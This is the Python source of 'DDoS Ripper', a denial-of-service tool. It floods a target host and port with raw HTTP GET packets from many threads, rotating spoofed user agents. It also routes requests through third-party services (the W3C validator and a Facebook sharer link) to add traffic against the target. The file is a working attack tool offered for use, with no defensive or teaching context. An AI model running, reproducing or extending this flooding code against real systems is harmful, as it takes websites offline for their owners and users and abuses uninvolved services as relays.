import argparse,socket,urllib.request,threading,time,random
from queue import Queue
from colorama import Fore,init

print(" ____  ____       ____    ____  _                       \n|  _ \\|  _ \\  ___/ ___|  |  _ \\(_)_ __  _ __   ___ _ __ \n| | | | | | |/ _ \\___ \\  | |_) | | '_ \\| '_ \\ / _ \\ '__|\n| |_| | |_| | (_) |__) | |  _ <| | |_) | |_) |  __/ |   \n|____/|____/ \\___/____/  |_| \\_\\_| .__/| .__/ \\___|_|   \n                                 |_|   |_|              \n")

init()
RESET = Fore.RESET
GREEN = Fore.GREEN
RED = Fore.RED
MAGENTA = Fore.MAGENTA
BLUE = Fore.BLUE

def user_agent():
    global uagent
    uagent = []
    uagent.append('Mozilla/5.0 (iPhone; CPU iPhone OS 18_3_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.3.1 Mobile/15E148 Safari/604.1')
    uagent.append('Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36')
    uagent.append('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0')
    uagent.append('Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0')
    uagent.append('Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0')
    uagent.append('Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:137.0) Gecko/20100101 Firefox/137.0')
    uagent.append('Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0')
    return(uagent)

def my_bots():
    global bots
    bots = []
    bots.append('http://validator.w3.org/check?uri=')
    bots.append('http://facebook.com/sharer/sharer.php?=')
    return(bots)

def bot_rippering(url):
    try:
        while True:
            req = urllib.request.urlopen(urllib.request.Request(url, headers={'User-Agent': random.choice(uagent)}))
            print(f"{MAGENTA}bot is rippering...{RESET}")
            time.sleep(.1)
    except:
        time.sleep(.1)

def down_it(item):
    try:
        while True:
            packet = str("GET / HTTP/1.1\nHost: " + host + "\n\nUser-Agent: " + random.choice(uagent) + "\n" + data).encode('utf-8')
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((host,int(port)))
            if s.sendto(packet, (host,int(port))):
                s.shutdown(1)
                print(f"{GREEN}{time.ctime(time.time())} <--packet sent! rippering-->{RESET}")
            else:
                s.shutdown(1)
                print(f"{RED}shut<->down{RESET}")
            time.sleep(.1)
    except:
        print(f"{RED}no connection! web server maybe down{RESET}")
        time.sleep(.1)

def dos():
    while True:
        item = q.get()
        down_it(item)
        q.task_done()

def dos2():
    while True:
        item = w.get()
        bot_rippering(random.choice(bots) + 'http://' + host)
        w.task_done()

def get_parameters():
    global host
    global port
    global thr
    global item

    parser = argparse.ArgumentParser(description="DDoS Ripper tool written in python.")
    parser.add_argument("host", type=str, help="Target hostname/IP.")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target port.")
    parser.add_argument("-t", "--thr", type=int, default=100, help="Target threads.")

    args = parser.parse_args()

    host = args.host
    port = args.port
    thr = args.thr

global data
headers = open("headers.txt", "r")
data = headers.read()
headers.close()

q = Queue()
w = Queue()

if __name__ == "__main__":
    get_parameters()
    print(f"{GREEN}Hostname/IP: {host} Port: {str(port)} Threads: {thr}{RESET}")
    print(f"{BLUE}please wait...{RESET}")
    user_agent()
    my_bots()
    time.sleep(5)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host,int(port)))
        s.settimeout(1)
    except:
        print(f"{RED}check server ip and port{RESET}")

    while True:
        for i in range(int(thr)):
            t = threading.Thread(target=dos)
            t.daemon = True
            t.start()
            t2 = threading.Thread(target=dos2)
            t2.daemon = True
            t2.start()
        start = time.time()

        item = 0
        while True:
            if (item > 1800):
                item = 0
                time.sleep(.1)
            item += 1
            q.put(item)
            w.put(item)
        q.join()
    w.join()